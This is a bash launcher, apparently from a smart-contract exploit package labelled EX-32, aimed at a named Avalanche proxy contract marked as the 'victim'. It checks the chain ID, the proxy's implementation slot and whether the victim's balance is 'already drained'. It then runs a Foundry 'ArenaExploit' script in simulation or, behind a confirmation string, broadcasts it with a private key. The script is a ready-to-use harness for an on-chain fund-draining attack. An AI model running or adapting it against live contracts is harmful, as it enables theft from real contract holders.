#!/usr/bin/env bash
# EX-32 Arena SocialFi legacy proxy — guarded preflight / dry-run / broadcast entry point.
# Default mode is dry-run (forge script WITHOUT --broadcast). No keys are printed or written.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODE="dryrun"
for arg in "$@"; do
  case "$arg" in
    --preflight) MODE="preflight" ;;
    --dry-run|--simulate) MODE="dryrun" ;;
    --broadcast) MODE="broadcast" ;;
    -h|--help)
      echo "Usage: RPC_URL=... ./submit.sh [--preflight|--dry-run|--broadcast]"
      exit 0
      ;;
    *) echo "Unknown argument: $arg" >&2; exit 2 ;;
  esac
done

sanitize() { sed -E 's#https?://[^[:space:]"'"'"']+#<rpc-url>#g'; }

: "${RPC_URL:?set RPC_URL}"
VICTIM="0x7aacf52EA985a98220D395DD162194521704bd82"
IMPL_EXPECTED="0xef2e3887bc063375078cb9f5d92f81d504f81875"
SLOT_IMPL="0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
MIN_BAL="810000000000000000"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "43114" ]; then
  echo "ABORT: RPC chain id is $CHAIN_ID, expected 43114" >&2
  exit 1
fi

CODE="$(cast code "$VICTIM" --rpc-url "$RPC_URL")"
if [ "${#CODE}" -le 2 ]; then
  echo "ABORT: no code at victim $VICTIM" >&2
  exit 1
fi

IMPL_STORAGE="$(cast storage "$VICTIM" "$SLOT_IMPL" --rpc-url "$RPC_URL")"
IMPL="0x${IMPL_STORAGE: -40}"
if [ "$(echo "$IMPL" | tr '[:upper:]' '[:lower:]')" != "$IMPL_EXPECTED" ]; then
  echo "ABORT: EIP-1967 implementation is $IMPL, expected $IMPL_EXPECTED (upgraded/changed)" >&2
  exit 1
fi

BAL="$(cast balance "$VICTIM" --rpc-url "$RPC_URL")"
if [ "$BAL" -lt "$MIN_BAL" ]; then
  echo "ABORT: victim balance $BAL wei < $MIN_BAL (already drained or changed)" >&2
  exit 1
fi

echo "preflight: chain=$CHAIN_ID block=$(cast block-number --rpc-url "$RPC_URL") victim=$VICTIM impl=$IMPL balance_wei=$BAL"

if [ "$MODE" = "preflight" ]; then
  echo "preflight: OK (read-only). Dry-run/broadcast not requested."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY (never printed)}"

if [ "$MODE" = "broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES_BROADCAST_43114_ARENA" ]; then
    echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_43114_ARENA" >&2
    exit 1
  fi
  echo "broadcast: confirmation gate accepted; submitting single-tx ArenaRunner deployment"
else
  echo "dry-run: simulating via forge script without --broadcast (nothing is sent)"
fi

export RPC_URL PRIVATE_KEY
cd "$SCRIPT_DIR"
if [ "$MODE" = "broadcast" ]; then
  forge script script/ArenaExploit.s.sol:ArenaExploitScript --rpc-url "$RPC_URL" --broadcast -vv
else
  forge script script/ArenaExploit.s.sol:ArenaExploitScript --rpc-url "$RPC_URL" -vv
fi
